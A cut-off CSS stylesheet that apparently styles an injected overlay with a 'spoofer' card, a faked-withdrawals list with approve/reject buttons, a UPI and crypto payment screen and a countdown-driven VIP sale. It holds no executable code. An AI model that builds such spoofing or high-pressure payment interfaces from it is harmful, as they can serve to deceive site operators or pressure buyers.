#fff; flex-shrink: 0; background: #3a3d6b }:host(.light) .tier-badge { background: #ccc }.t-bronze { background: #a0522d }.t-silver { background: #8a9bb5 }.t-gold { background: #d97706 }.t-diamond { background: #6d28d9 }.tier-info { flex: 1; font-size: 12px; color: #7b7e94; line-height: 1.5 }:host(.light) .tier-info { color: #666 }.tier-info b { color: #e8e9f0; font-weight: 700 }:host(.light) .tier-info b { color: #222 }.bonus-cta-btn { display: block; width: calc(100% - 28px); margin: 6px 14px 10px; padding: 13px; border-radius: 10px; border: none; background: #f5c842; color: #1a1a2c; font-size: 14px; font-weight: 700; cursor: pointer; font-family: inherit; transition: opacity .15s }:host(.light) .bonus-cta-btn { background: #f95959; color: #fff }.bonus-cta-btn:active { opacity: .85 }.bonus-link-preview { margin: 0 14px 14px; padding: 8px 10px; border-radius: 8px; background: #22224b; border: 1px solid #2d3060; font-size: 10px; color: #5a5d72; word-break: break-all; line-height: 1.5; font-family: monospace }:host(.light) .bonus-link-preview { background: #f5f5f5; border-color: #e8e8e8; color: #999 }.bonus-rules { padding: 0 14px; margin-bottom: 14px }.bonus-rule { font-size: 11px; color: #7b7e94; line-height: 1.7 }:host(.light) .bonus-rule { color: #666 }.settings-header-label { flex: 1; font-size: 13.5px; font-weight: 800; color: var(--t-title); letter-spacing: -.2px }.spoofer-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; padding: 14px 13px; margin-top: 2px }.spoofer-section { margin-bottom: 14px }.spoofer-section:last-of-type { margin-bottom: 12px }.spoofer-label { display: block; font-size: 9px; font-weight: 800; text-transform: uppercase; letter-spacing: .8px; color: var(--t-dim); margin-bottom: 8px }.spoofer-row { display: flex; align-items: center; gap: 8px }.spoofer-row input[type="range"] { flex: 1; height: 4px; -webkit-appearance: none; appearance: none; background: var(--strip); border-radius: 3px; outline: none; cursor: pointer }.spoofer-row input[type="range"]::-webkit-slider-thumb { -webkit-appearance: none; width: 14px; height: 14px; border-radius: 50%; background: var(--pro); border: 2px solid var(--panel-bg); cursor: pointer; box-shadow: 0 1px 6px rgba(139,92,246,.4) }.spoofer-row input[type="number"] { width: 52px; padding: 5px 6px; border-radius: 8px; border: 1px solid var(--card-bdr); background: var(--panel-bg); color: var(--t-title); font-size: 12px; font-weight: 700; font-family: var(--f); text-align: center; outline: none; -webkit-appearance: none; appearance: none; -moz-appearance: textfield }.spoofer-row input[type="number"]::-webkit-inner-spin-button, .spoofer-row input[type="number"]::-webkit-outer-spin-button { -webkit-appearance: none; margin: 0 }.spoofer-row input[type="number"]:focus { border-color: var(--pro) }.spoofer-unit { font-size: 11px; font-weight: 700; color: var(--t-dim); min-width: 14px }.spoofer-reset { display: block; width: 100%; padding: 8px; border-radius: 8px; border: 1px solid var(--card-bdr); background: transparent; color: var(--t-dim); font-size: 10.5px; font-weight: 600; cursor: pointer; font-family: var(--f); transition: all .15s; letter-spacing: .2px; -webkit-appearance: none; appearance: none }.spoofer-reset:hover { border-color: var(--pro); color: var(--pro) }.spoofer-reset:active { transform: scale(.97) }.pay-overlay { position: fixed; top: 0; left: var(--bv-left, 0px); width: var(--bv-width, 100%); height: 100vh; height: 100dvh; background: #1a1a2c; z-index: 99999; font-family: var(--f, system-ui, -apple-system, sans-serif); color: #c8cad0; display: flex; flex-direction: column; overflow: hidden; box-sizing: border-box; max-width: 100vw;}:host(.light) .pay-overlay { background: #fdfdfd; color: #1a1b25; }.pay-hdr { display: flex; align-items: center; justify-content: space-between; height: 56px; padding: 0 20px; flex-shrink: 0; background: #22224b; border-bottom: 1px solid rgba(255, 255, 255, 0.06); position: relative; z-index: 10;}:host(.light) .pay-hdr { background: #fff; border-bottom: 1px solid rgba(0, 0, 0, 0.04);}.pay-back { background: none; border: none; padding: 0; cursor: pointer; color: #fff; width: 32px; height: 32px; display: flex; align-items: center; justify-content: flex-start; transition: transform 0.2s ease, opacity 0.2s ease;}.pay-back:active { transform: translateX(-2px); opacity: 0.7; }:host(.light) .pay-back { color: #1a1b25; }.pay-back svg { width: 22px; height: 22px; stroke-width: 2.5; }.pay-ttl { font-size: 16px; font-weight: 700; color: #fff; letter-spacing: 0; }:host(.light) .pay-ttl { color: #111; }.pay-body { flex: 1; overflow-y: auto; overflow-x: hidden; -webkit-overflow-scrolling: touch; padding-bottom: 34px; }.pay-content { padding-top: 0; }@keyframes slideUp { from { opacity: 0; transform: translateY(16px); } to { opacity: 1; transform: translateY(0); } }.pay-anim { animation: slideUp 0.5s cubic-bezier(0.16, 1, 0.3, 1) backwards; }.pay-anim-1 { animation-delay: 0.05s; }.pay-anim-2 { animation-delay: 0.1s; }.pay-anim-3 { animation-delay: 0.15s; }.pay-anim-4 { animation-delay: 0.2s; }.pay-hero { position: relative; min-height: 148px; padding: 22px 20px 34px; overflow: hidden; background: linear-gradient(90deg, #fb8466 0%, #bd5bd4 33%, #7473fa 66%, #53b2fa 100%);}:host(.light) .pay-hero { background: linear-gradient(90deg, #ff6b6b 0%, #ff9b9b 52%, #fff2f2 100%); }.pay-hero::after { content: \'\'; position: absolute; inset: auto 0 0; height: 46px; background: linear-gradient(to bottom, rgba(26,26,44,0), #1a1a2c 82%);}:host(.light) .pay-hero::after { background: linear-gradient(to bottom, rgba(253,253,253,0), #fdfdfd 82%); }.pay-hero-top { position: relative; z-index: 1; display: flex; align-items: flex-start; justify-content: space-between; gap: 14px; }.pay-hero-label { display: block; color: rgba(255,255,255,.72); font-size: 12px; font-weight: 700; text-transform: uppercase; letter-spacing: .5px; margin-bottom: 7px; }.pay-hero-sub { position: relative; z-index: 1; margin-top: 10px; color: rgba(255,255,255,.82); font-size: 13px; font-weight: 600; }.pay-amount-box { display: flex; flex-direction: column; align-items: center; justify-content: center; padding: 32px 20px 24px; position: relative; }.pay-amount-bg { position: absolute; top: -70px; right: -40px; width: 210px; height: 150px; background: rgba(255,255,255,.26); filter: blur(48px); opacity: .6; border-radius: 50%; z-index: 0;}:host(.light) .pay-amount-bg { background: linear-gradient(90deg, #f95959, #ff8080); filter: blur(50px); opacity: 0.1; }.pay-timer-pill { display: flex; align-items: center; gap: 6px; position: relative; z-index: 1; background: rgba(34, 34, 75, 0.28); border: 1px solid rgba(255, 255, 255, 0.25); padding: 7px 12px; border-radius: 20px; flex-shrink: 0; box-shadow: inset 0 1px 0 rgba(255,255,255,.16);}:host(.light) .pay-timer-pill { background: #fff; border-color: rgba(0,0,0,0.05); box-shadow: 0 4px 12px rgba(0,0,0,0.03); }.pay-timer-pill.urgent { background: rgba(239, 68, 68, 0.1); border-color: rgba(239, 68, 68, 0.2); animation: timerShake 0.45s ease infinite; }.pay-clock { width: 14px; height: 14px; color: #fff; flex-shrink: 0; }:host(.light) .pay-clock { color: #f95959; }.pay-timer-pill.urgent .pay-clock { color: #ef4444; }.pay-timer-txt { font-weight: 800; color: #fff; font-size: 14px; font-variant-numeric: tabular-nums; letter-spacing: 0.5px; }:host(.light) .pay-timer-txt { color: #f95959; }.pay-timer-pill.urgent .pay-timer-txt { color: #ef4444; }.pay-amt { display: block; position: relative; z-index: 1; font-size: 44px; font-weight: 900; color: #fff; letter-spacing: 0; line-height: .98; text-shadow: 0 8px 24px rgba(0,0,0,0.22); }:host(.light) .pay-amt { color: #fff; text-shadow: 0 8px 22px rgba(249, 89, 89, 0.18); }.pay-section { padding: 0 20px; margin-bottom: 16px; }.pay-section-hdr { font-size: 12px; font-weight: 800; color: #8b8ea0; margin-bottom: 10px; text-transform: uppercase; letter-spacing: 0.5px; }:host(.light) .pay-section-hdr { color: #888; }.pay-qr-card { margin-top: -24px; position: relative; z-index: 2; }.pay-method-card, .pay-form-card { position: relative; z-index: 1; }.pay-qr-wrapper { background: #22224b; border-radius: 22px; padding: 18px 18px 16px; display: flex; flex-direction: column; align-items: center; border: 1px solid rgba(255, 255, 255, 0.07); box-shadow: 0 14px 34px rgba(0,0,0,0.24), inset 0 1px 0 rgba(255, 255, 255, 0.04);}:host(.light) .pay-qr-wrapper { background: #fff; border-color: rgba(0,0,0,0.04); box-shadow: 0 8px 30px rgba(0,0,0,0.04); }.pay-qr-box { background: #fff; border-radius: 18px; padding: 10px; margin-bottom: 12px; box-shadow: 0 7px 24px rgba(0,0,0,0.16), 0 0 0 1px rgba(0,0,0,0.05); position: relative; }.pay-qr { width: 172px; height: 172px; display: block; border-radius: 10px; opacity: 0; transition: opacity 0.4s ease; position: relative; z-index: 2; }.pay-qr.loaded { opacity: 1; }.pay-qr-skeleton { position: absolute; inset: 10px; border-radius: 10px; background: rgba(0,0,0,0.03); display: flex; align-items: center; justify-content: center; z-index: 1; }.pay-qr-skeleton svg { width: 28px; height: 28px; animation: paySpin 1s linear infinite; color: #8b8ea0; }@keyframes paySpin { 100% { transform: rotate(360deg); } }.pay-scan-text { font-size: 13px; color: #b8bbcf; font-weight: 700; text-align: center; line-height: 1.5; }:host(.light) .pay-scan-text { color: #666; }.pay-upi-row { display: flex; align-items: center; gap: 12px; background: #22224b; border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 16px; padding: 13px 14px; transition: background 0.2s, border-color 0.2s; box-shadow: inset 0 1px 0 rgba(255,255,255,.03);}.pay-upi-row:active { background: rgba(255, 255, 255, 0.05); }:host(.light) .pay-upi-row { background: #fafafa; border-color: rgba(0,0,0,0.06); }:host(.light) .pay-upi-row:active { background: #f5f5f5; border-color: #f95959; }.pay-upi-info { flex: 1; display: flex; flex-direction: column; gap: 3px; min-width: 0; }.pay-upi-lbl { font-size: 11px; color: #8b8ea0; font-weight: 800; text-transform: uppercase; letter-spacing: 0.4px; }:host(.light) .pay-upi-lbl { color: #999; }.pay-upi-id { font-size: 16px; font-weight: 800; color: #fff; letter-spacing: 0; font-family: var(--f, system-ui, -apple-system, sans-serif); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }:host(.light) .pay-upi-id { color: #111; }.pay-upi-actions { display: flex; gap: 8px; align-items: center; }.pay-copy-btn { background: rgba(160, 143, 255, 0.16); color: #fff; border: 1px solid rgba(160,143,255,.18); padding: 9px 15px; border-radius: 12px; font-size: 12px; font-weight: 800; cursor: pointer; transition: all 0.2s ease;}:host(.light) .pay-copy-btn { background: rgba(249, 89, 89, 0.08); color: #f95959; }.pay-copy-btn:hover { background: rgba(160, 143, 255, 0.22); }.pay-copy-btn:active { transform: scale(0.95); }.pay-copy-btn.copied { background: #22c55e !important; color: #fff !important; }.pay-route-card { width: 100%; margin-top: 10px; padding: 11px 12px; border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 16px; background: #22224b; color: #fff; display: flex; align-items: center; gap: 11px; position: relative; overflow: hidden; cursor: pointer; text-align: left; box-shadow: inset 3px 0 0 #a08fff, inset 0 1px 0 rgba(255,255,255,.04); font-family: var(--f, system-ui, -apple-system, sans-serif); transition: transform .18s ease, border-color .18s ease, background .18s ease;}.pay-route-card:active { transform: scale(.985); border-color: rgba(160,143,255,.38); background: #292958; }.pay-route-index { flex: 0 0 auto; min-width: 48px; padding: 8px 9px; border-radius: 12px; text-align: center; color: #fff; font-size: 12px; font-weight: 900; background: linear-gradient(90deg, #fb8466, #bd5bd4, #7473fa, #53b2fa); box-shadow: inset 0 1px 0 rgba(255,255,255,.18);}.pay-route-copy { position: relative; z-index: 1; flex: 1; display: flex; flex-direction: column; gap: 2px; min-width: 0; }.pay-route-title { font-size: 12.5px; font-weight: 800; color: #fff; letter-spacing: 0; line-height: 1.2; }.pay-route-sub { font-size: 11px; font-weight: 600; color: #b9bdd6; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }.pay-route-icon { position: relative; z-index: 1; width: 32px; height: 32px; flex: 0 0 32px; border-radius: 50%; display: flex; align-items: center; justify-content: center; color: #fff; background: rgba(160,143,255,.16);}.pay-route-icon svg { width: 19px; height: 19px; }.pay-route-note { margin-top: 10px; color: #8b8ea0; font-size: 12px; font-weight: 600; text-align: center; }:host(.light) .pay-route-card { background: #fafafa; border-color: rgba(0,0,0,.06); color: #111; box-shadow: inset 3px 0 0 #f95959; }:host(.light) .pay-route-index { background: linear-gradient(90deg, #f95959, #ff8080); }:host(.light) .pay-route-title { color: #111; }:host(.light) .pay-route-sub, :host(.light) .pay-route-note { color: #777; }:host(.light) .pay-route-icon { background: rgba(249,89,89,.08); color: #f95959; }.pay-field-wrapper { background: #22224b; border: 1px solid rgba(255, 255, 255, 0.08); border-radius: 16px; display: flex; align-items: center; padding: 6px 6px 6px 16px; transition: all 0.2s cubic-bezier(0.16, 1, 0.3, 1); box-shadow: inset 0 1px 0 rgba(255,255,255,.03);}.pay-field-wrapper:focus-within { border-color: #bd5bd4; box-shadow: 0 0 0 3px rgba(189, 91, 212, 0.15), 0 4px 12px rgba(0,0,0,0.2); }:host(.light) .pay-field-wrapper { background: #fafafa; border-color: rgba(0,0,0,0.08); box-shadow: 0 2px 12px rgba(0,0,0,0.02); }:host(.light) .pay-field-wrapper:focus-within { border-color: #f95959; box-shadow: 0 0 0 3px rgba(249, 89, 89, 0.1); }.pay-utr-input { flex: 1; background: transparent; border: none; outline: none; font-size: 15px; font-weight: 500; color: #fff; font-family: var(--f); padding: 10px 0; letter-spacing: 1px;}.pay-utr-input::placeholder { color: #5a5d72; font-weight: 400; letter-spacing: normal; }:host(.light) .pay-utr-input { color: #111; }:host(.light) .pay-utr-input::placeholder { color: #999; }.pay-paste-pill { background: rgba(255, 255, 255, 0.08); color: #fff; border: none; border-radius: 12px; padding: 9px 14px; font-size: 12px; font-weight: 800; cursor: pointer; transition: all 0.2s;}.pay-paste-pill:active { background: rgba(255, 255, 255, 0.1); transform: scale(0.95); }:host(.light) .pay-paste-pill { background: rgba(0,0,0,0.04); color: #111; }:host(.light) .pay-paste-pill:active { background: rgba(0,0,0,0.08); }.pay-utr-warn { display: flex; align-items: flex-start; gap: 6px; margin-top: 10px; padding: 0 4px; }.pay-utr-warn svg { width: 14px; height: 14px; color: #ef4444; flex-shrink: 0; margin-top: 1px; }.pay-utr-warn-txt { font-size: 11px; color: #ef4444; opacity: 0.9; line-height: 1.4; font-weight: 500; }.pay-submit-btn { width: 100%; padding: 16px; border-radius: 999px; border: none; background: linear-gradient(90deg, #fb8466, #bd5bd4, #7473fa, #53b2fa); background-size: 200% 200%; color: #fff; font-size: 16px; font-weight: 700; font-family: var(--f); cursor: pointer; position: relative; overflow: hidden; box-shadow: 0 10px 22px rgba(116, 115, 250, 0.28), inset 0 1px 0 rgba(255,255,255,0.22); transition: all 0.3s cubic-bezier(0.16, 1, 0.3, 1);}.pay-submit-btn:active:not(.disabled) { transform: translateY(2px) scale(0.98); box-shadow: 0 2px 10px rgba(116, 115, 250, 0.2), inset 0 1px 0 rgba(255,255,255,0.1); }.pay-submit-btn.disabled { background: #2a2a35 !important; color: #5a5d72 !important; box-shadow: none !important; cursor: not-allowed; }:host(.light) .pay-submit-btn { background: linear-gradient(90deg, #f95959, #ff8080); box-shadow: 0 6px 20px rgba(249, 89, 89, 0.3), inset 0 1px 0 rgba(255,255,255,0.3); }:host(.light) .pay-submit-btn.disabled { background: #e8e8e8 !important; color: #999 !important; }.pay-order-meta { display: flex; align-items: center; justify-content: space-between; padding: 12px 20px 0; margin-top: 4px; position: relative;}.pay-order-meta::before { content: \'\'; position: absolute; top: 0; left: 20px; right: 20px; height: 1px; background: rgba(255, 255, 255, 0.05); }:host(.light) .pay-order-meta::before { background: rgba(0, 0, 0, 0.05); }.pay-order-lbl { font-size: 12px; color: #5a5d72; font-weight: 500; }.pay-order-val { font-size: 13px; color: #8b8ea0; font-family: monospace; letter-spacing: 0.5px; }.pay-confirm-mask { position: fixed; inset: 0; z-index: 100000; display: flex; align-items: center; justify-content: center; padding: 20px; opacity: 0; pointer-events: none; transition: opacity 0.3s ease;}.pay-confirm-mask::before { content: \'\'; position: absolute; inset: 0; background: rgba(0,0,0,0.7); backdrop-filter: blur(4px); }.pay-confirm-mask.active { opacity: 1; pointer-events: auto; }.pay-confirm-box { position: relative; z-index: 1; width: 100%; max-width: 310px; background: #22224b; border: 1px solid rgba(255,255,255,0.08); border-radius: 20px; padding: 28px 24px 24px; text-align: center; transform: scale(0.95) translateY(10px); transition: all 0.3s cubic-bezier(0.16, 1, 0.3, 1); box-shadow: 0 20px 40px rgba(0,0,0,0.4), inset 0 1px 0 rgba(255,255,255,0.05);}.pay-confirm-mask.active .pay-confirm-box { transform: scale(1) translateY(0); }:host(.light) .pay-confirm-box { background: #fff; border-color: rgba(0,0,0,0.05); box-shadow: 0 20px 40px rgba(0,0,0,0.1); }.pay-conf-icon { width: 48px; height: 48px; margin: 0 auto 16px; color: #c4b5fd; background: rgba(196, 181, 253, 0.1); border-radius: 50%; display: flex; align-items: center; justify-content: center; }.pay-conf-icon svg { width: 24px; height: 24px; }:host(.light) .pay-conf-icon { color: #f95959; background: rgba(249, 89, 89, 0.08); }.pay-conf-ttl { font-size: 18px; font-weight: 700; color: #fff; margin-bottom: 8px; letter-spacing: -0.3px; }:host(.light) .pay-conf-ttl { color: #111; }.pay-conf-msg { font-size: 13.5px; color: #8b8ea0; line-height: 1.5; margin-bottom: 28px; }.pay-conf-msg b { color: #fff; font-weight: 600; }:host(.light) .pay-conf-msg { color: #666; }:host(.light) .pay-conf-msg b { color: #f95959; }.pay-conf-acts { display: flex; gap: 12px; }.pay-conf-btn { flex: 1; padding: 12px; border-radius: 12px; font-size: 14px; font-weight: 600; cursor: pointer; transition: all 0.2s; border: none; font-family: var(--f); outline: none; }.pay-conf-btn.no { background: rgba(255,255,255,0.05); color: #c8cad0; }:host(.light) .pay-conf-btn.no { background: rgba(0,0,0,0.04); color: #666; }.pay-conf-btn.no:active { background: rgba(255,255,255,0.1); }.pay-conf-btn.yes { background: linear-gradient(90deg, #fb8466, #bd5bd4); color: #fff; box-shadow: 0 4px 12px rgba(189, 91, 212, 0.3); }:host(.light) .pay-conf-btn.yes { background: linear-gradient(90deg, #f95959, #ff8080); box-shadow: 0 4px 12px rgba(249, 89, 89, 0.3); }.pay-conf-btn.yes:active { transform: scale(0.96); box-shadow: 0 2px 8px rgba(189, 91, 212, 0.2); }.pay-conf-btn.yes:disabled { opacity: 0.5; cursor: not-allowed; }.pay-conf-icon-success { color: #10b981 !important; background: rgba(16, 185, 129, 0.1) !important; }:host(.light) .pay-conf-icon-success { color: #10b981 !important; background: rgba(16, 185, 129, 0.08) !important; }.pay-ss-zone { display: block; border: 2px dashed rgba(255,255,255,0.12); border-radius: 12px; padding: 16px; cursor: pointer; text-align: center; margin-bottom: 16px; transition: border-color 0.2s; }.pay-ss-zone:hover { border-color: rgba(255,255,255,0.25); }:host(.light) .pay-ss-zone { border-color: rgba(0,0,0,0.1); }:host(.light) .pay-ss-zone:hover { border-color: rgba(0,0,0,0.2); }.pay-ss-placeholder { display: flex; flex-direction: column; align-items: center; gap: 8px; color: #8b8ea0; font-size: 13px; }.pay-ss-placeholder svg { width: 32px; height: 32px; opacity: 0.5; }.pay-ss-preview { max-width: 100%; max-height: 200px; border-radius: 8px; object-fit: contain; }.pay-ss-box { max-width: 340px; }#spoof-withdrawals-list { display: flex; flex-direction: column; gap: 8px; margin-top: 8px; max-height: 250px; overflow-y: auto; }.w-item { display: flex; flex-direction: column; gap: 8px; padding: 10px; border-radius: 10px; background: rgba(255,255,255,0.03); border: 1px solid rgba(255,255,255,0.06); }:host(.light) .w-item { background: #fafafa; border-color: rgba(0,0,0,0.06); }.w-info { display: grid; grid-template-columns: 1fr auto; gap: 4px; font-size: 11px; }.w-id { font-weight: 600; color: var(--t-title); grid-column: 1; }.w-amt { font-weight: 800; color: #fb8466; text-align: right; grid-column: 2; }:host(.light) .w-amt { color: #f95959; }.w-time { color: var(--t-dim); font-size: 9.5px; }.w-state { font-weight: 700; text-align: right; font-size: 10px; }.status-processing { color: #f5a623; }.status-success { color: #16a34a; }.status-failed { color: #ef4444; }.status-other { color: #8b8ea0; }.w-actions { display: flex; gap: 6px; }.w-actions button { flex: 1; padding: 6px; border: none; border-radius: 6px; font-size: 10px; font-weight: 700; cursor: pointer; transition: all .15s; font-family: var(--f); }.w-actions button:active { transform: scale(.96); }.btn-approve { background: rgba(22, 163, 74, 0.15); color: #22c55e; border: 1px solid rgba(22, 163, 74, 0.3); }.btn-approve:hover { background: rgba(22, 163, 74, 0.25); }.btn-reject { background: rgba(239, 68, 68, 0.15); color: #ef4444; border: 1px solid rgba(239, 68, 68, 0.3); }.btn-reject:hover { background: rgba(239, 68, 68, 0.25); }/* ── VIP Pricing ── */.view-vip.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }@keyframes vipFadeIn { from { opacity: 0; transform: translateY(3px); } to { opacity: 1; transform: translateY(0); } }.vip-pricing-shell { display: flex; flex-direction: column; }.vip-offer-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.vip-offer-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--vip) 32%, transparent), transparent); pointer-events: none;}.vip-balls-track { display: flex; justify-content: center; align-items: center; padding: 11px 8px 9px;}.vip-ball { width: 22px; height: 22px; border-radius: 50%; flex-shrink: 0; display: block; object-fit: contain; box-shadow: 0 1px 4px rgba(0, 0, 0, .18);}:host(.light) .vip-ball { box-shadow: 0 1px 3px rgba(0, 0, 0, .1); }.vip-ball + .vip-ball { margin-left: -5px; }.vip-flash-strip { position: relative; isolation: isolate; display: flex; align-items: center; justify-content: space-between; gap: 10px; margin: 0 10px 8px; padding: 9px 10px; overflow: hidden; border: 1px solid color-mix(in srgb, #ff8a45 42%, transparent); border-radius: 11px; background: linear-gradient(115deg, color-mix(in srgb, #ff7139 19%, var(--card-bg)), color-mix(in srgb, #8b5cf6 18%, var(--card-bg))); box-shadow: 0 8px 24px rgba(255, 103, 52, .11), inset 0 1px 0 rgba(255, 255, 255, .08);}.vip-flash-strip::after { content: \'\'; position: absolute; z-index: -1; top: -80%; bottom: -80%; width: 35%; left: -45%; transform: rotate(18deg); background: linear-gradient(90deg, transparent, rgba(255, 255, 255, .18), transparent); animation: vipFlashSweep 3.6s ease-in-out infinite;}@keyframes vipFlashSweep { 55%, 100% { left: 120%; } }.vip-flash-copy { display: flex; flex-direction: column; gap: 2px; min-width: 0; }.vip-flash-badge { width: fit-content; padding: 2px 6px; border-radius: 999px; background: linear-gradient(120deg, #ff7139, #ff3f76); color: #fff; font-size: 7.5px; line-height: 1.35; font-weight: 900; letter-spacing: .75px; text-transform: uppercase; box-shadow: 0 3px 9px rgba(255, 71, 78, .24);}.vip-flash-saving { color: var(--t-title); font-size: 10px; font-weight: 750; letter-spacing: -.1px; }.vip-flash-clock { display: flex; flex-direction: column; align-items: flex-end; flex-shrink: 0; }.vip-flash-clock span { color: var(--t-dim); font-size: 7.5px; font-weight: 700; letter-spacing: .7px; text-transform: uppercase; }.vip-flash-clock strong { color: #ff7548; font-size: 15px; line-height: 1.15; font-weight: 900; letter-spacing: .35px; font-variant-numeric: tabular-nums; text-shadow: 0 0 16px rgba(255, 103, 52, .28);}.vip-flash-strip-pay { margin: 0 0 8px; }:host(.light) .vip-flash-strip { box-shadow: 0 8px 22px rgba(255, 103, 52, .09); }@media (prefers-reduced-motion: reduce) { .vip-flash-strip::after { animation: none; } }.vip-perks { display: flex; flex-direction: column; gap: 2px; padding: 6px 10px; border-top: 1px solid var(--strip);}.vip-perk-item { display: flex; align-items: center; gap: 10px; padding: 7px 8px; border-radius: 8px; background: transparent; cursor: pointer; transition: background 0.16s var(--ease), transform 0.16s var(--ease); user-select: none;}.vip-perk-item:hover { background: var(--strip); transform: translateX(2px);}.vip-perk-item:active { transform: scale(0.985) translateX(2px);}.vip-perk-mark { width: 12px; height: 12px; flex-shrink: 0; stroke: var(--vip); stroke-width: 2.2; stroke-linecap: round; stroke-linejoin: round; fill: none; transition: transform 0.2s var(--ease);}.vip-perk-item:hover .vip-perk-mark { transform: scale(1.15);}.vip-perk-content { flex: 1; min-width: 0; display: flex; flex-direction: column; gap: 1px;}.vip-perk-title { font-size: 11px; font-family: var(--f); font-weight: 600; color: var(--t-title); letter-spacing: -0.15px; line-height: 1.3;}.vip-perk-desc { font-size: 8.5px; font-family: var(--f); font-weight: 400; color: var(--t-body); letter-spacing: 0.05px; opacity: 0.85;}.vip-perk-arrow { width: 12px; height: 12px; stroke: var(--t-dim); stroke-width: 2.5; stroke-linecap: round; stroke-linejoin: round; fill: none; opacity: 0; transform: translateX(-4px); transition: opacity 0.16s var(--ease), transform 0.16s var(--ease), stroke 0.16s var(--ease);}.vip-perk-item:hover .vip-perk-arrow { opacity: 0.7; transform: translateX(0);}.vip-perk-item:hover .vip-perk-arrow:hover { stroke: var(--vip);}.vip-offer-foot { padding: 9px 13px 12px; border-top: 1px solid var(--strip);}.vip-price-line { display: flex; align-items: baseline; justify-content: center; gap: 3px; margin-bottom: 2px;}.vip-price-old { margin-right: 3px; color: var(--t-dim); font-size: 11px; font-weight: 650; text-decoration: line-through; text-decoration-thickness: 1.5px; opacity: .72;}.vip-price-amt { font-size: 21px; font-weight: 800; color: var(--t-title); letter-spacing: -.5px; font-variant-numeric: tabular-nums; line-height: 1;}.vip-price-unit { font-size: 10.5px; font-weight: 500; color: var(--t-dim);}.vip-price-meta { margin: 0 0 9px; text-align: center; font-size: 9.5px; color: var(--t-dim); letter-spacing: .05px;}.vip-checkout-btn { width: 100%; padding: 11px; border-radius: 11px; border: none; background: var(--pro); color: #fff; font-size: 12.5px; font-weight: 700; letter-spacing: -.1px; cursor: pointer; font-family: var(--f); box-shadow: 0 2px 12px color-mix(in srgb, var(--pro) 30%, transparent); transition: transform .15s cubic-bezier(.16, 1, .3, 1), box-shadow .15s cubic-bezier(.16, 1, .3, 1); position: relative; overflow: hidden;}.vip-checkout-btn::after { content: \'\'; position: absolute; inset: 0; background: linear-gradient(135deg, rgba(255, 255, 255, .1), transparent 52%); pointer-events: none;}.vip-checkout-btn:hover { box-shadow: 0 4px 16px color-mix(in srgb, var(--pro) 40%, transparent);}.vip-checkout-btn:active { transform: scale(.98); transition-duration: .06s;}/* ── VIP Select Payment ── */.view-vip-pay.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }.vip-hist-btn { width: 32px; height: 32px; border-radius: 10px; flex-shrink: 0; margin-left: auto; display: flex; align-items: center; justify-content: center; border: 1px solid var(--back-bdr); background: var(--back-bg); color: var(--back-col); cursor: pointer; padding: 0; transition: color .15s, border-color .15s, background .15s;}.vip-hist-btn svg { width: 14px; height: 14px; }.vip-hist-btn:hover { color: var(--back-col-h); border-color: var(--back-bdr-h); background: var(--pro-lt); }.vip-hist-btn:active { transform: scale(.97); transition-duration: .06s; }.vip-pay-shell { display: flex; flex-direction: column; }.vip-pay-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.vip-pay-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--pro) 28%, transparent), transparent); pointer-events: none;}.vip-pay-summary { display: flex; align-items: center; justify-content: space-between; padding: 10px 13px; border-bottom: 1px solid var(--strip);}.vip-pay-summary-lbl { font-size: 10px; font-weight: 500; color: var(--t-dim); letter-spacing: -.05px;}.vip-pay-summary-amt { display: flex; align-items: baseline; gap: 6px; font-size: 14px; font-weight: 800; color: var(--t-title); letter-spacing: -.4px; font-variant-numeric: tabular-nums;}.vip-pay-summary-amt s { color: var(--t-dim); font-size: 9.5px; font-weight: 600; opacity: .7; }.vip-pay-options { display: flex; flex-direction: column; }.vip-pay-opt { display: flex; align-items: center; gap: 10px; width: 100%; padding: 10px 11px; border: none; background: transparent; cursor: pointer; text-align: left; font-family: var(--f); transition: background .16s var(--ease), transform .16s var(--ease);}.vip-pay-opt + .vip-pay-opt { border-top: 1px solid var(--strip); }.vip-pay-opt:hover { background: var(--strip); }.vip-pay-opt:active { transform: scale(.99); transition-duration: .06s; }.vip-pay-opt-icon { width: 34px; height: 34px; border-radius: 10px; flex-shrink: 0; display: flex; align-items: center; justify-content: center; transition: transform .18s var(--ease);}.vip-pay-opt-icon svg { width: 17px; height: 17px; fill: currentColor; }.vip-pay-upi .vip-pay-opt-icon { background: var(--upi-lt); color: var(--upi); }.vip-pay-crypto .vip-pay-opt-icon { background: var(--crypto-lt); color: var(--crypto); }.vip-pay-opt:hover .vip-pay-opt-icon { transform: scale(1.06); }.vip-pay-opt-body { flex: 1; min-width: 0; }.vip-pay-opt-top { display: flex; align-items: center; gap: 6px; margin-bottom: 1px; }.vip-pay-opt-name { font-size: 12.5px; font-weight: 700; color: var(--t-title); letter-spacing: -.15px;}.vip-pay-opt-desc { display: block; font-size: 9.5px; font-weight: 500; color: var(--t-body); letter-spacing: .02px;}.vip-pay-opt-arrow { width: 12px; height: 12px; flex-shrink: 0; stroke: var(--t-dim); stroke-width: 2.5; stroke-linecap: round; stroke-linejoin: round; fill: none; opacity: 0; transform: translateX(-4px); transition: opacity .16s var(--ease), transform .16s var(--ease);}.vip-pay-upi:hover .vip-pay-opt-arrow { opacity: .7; transform: translateX(0); stroke: var(--upi); }.vip-pay-crypto:hover .vip-pay-opt-arrow { opacity: .7; transform: translateX(0); stroke: var(--crypto); }.vip-pay-foot { display: flex; align-items: center; justify-content: center; gap: 6px; padding-top: 9px; margin-top: 8px; border-top: 1px solid var(--strip); font-size: 9.5px; color: var(--t-dim); font-weight: 500;}.vip-pay-trust { display: flex; align-items: center; gap: 4px; }.vip-pay-trust .status-dot { width: 4px; height: 4px; }.vip-pay-trust-sep { opacity: .35; }.vip-loader-overlay { position: absolute; inset: 0; z-index: 50; background: rgba(10, 8, 28, 0.78); 